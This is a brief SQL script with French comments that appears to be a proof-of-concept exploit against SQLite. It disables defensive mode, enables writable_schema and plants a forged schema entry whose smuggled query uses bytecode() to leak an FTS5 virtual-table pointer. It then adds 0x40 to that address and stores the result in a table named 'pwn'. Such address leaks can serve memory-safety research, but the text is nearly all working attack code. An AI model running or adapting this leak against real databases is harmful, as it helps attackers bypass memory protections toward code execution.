-- Variante : le pointeur fuit est converti en entier 64 bits et additionne (+0x40) EN SQL,
-- dans la meme requete smugglee. La table pwn de sortie contient l'adresse + 0x40 en hex (16 car.).
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft VALUES('hello');
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS WITH RECURSIVE p(s) AS (SELECT p4 FROM bytecode(''SELECT * FROM ft'') WHERE p4 LIKE ''vtab:%'' LIMIT 1), h(s) AS (SELECT CASE WHEN upper(substr(s,6,2))=''0X'' THEN upper(substr(s,8)) ELSE upper(substr(s,6)) END FROM p), n1(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr(''0123456789ABCDEF'',substr(h.s,i,1))-1 FROM n1,h WHERE i<=length(h.s)) SELECT printf(''%016X'', n+64) AS v FROM n1 WHERE i>length((SELECT s FROM h))');
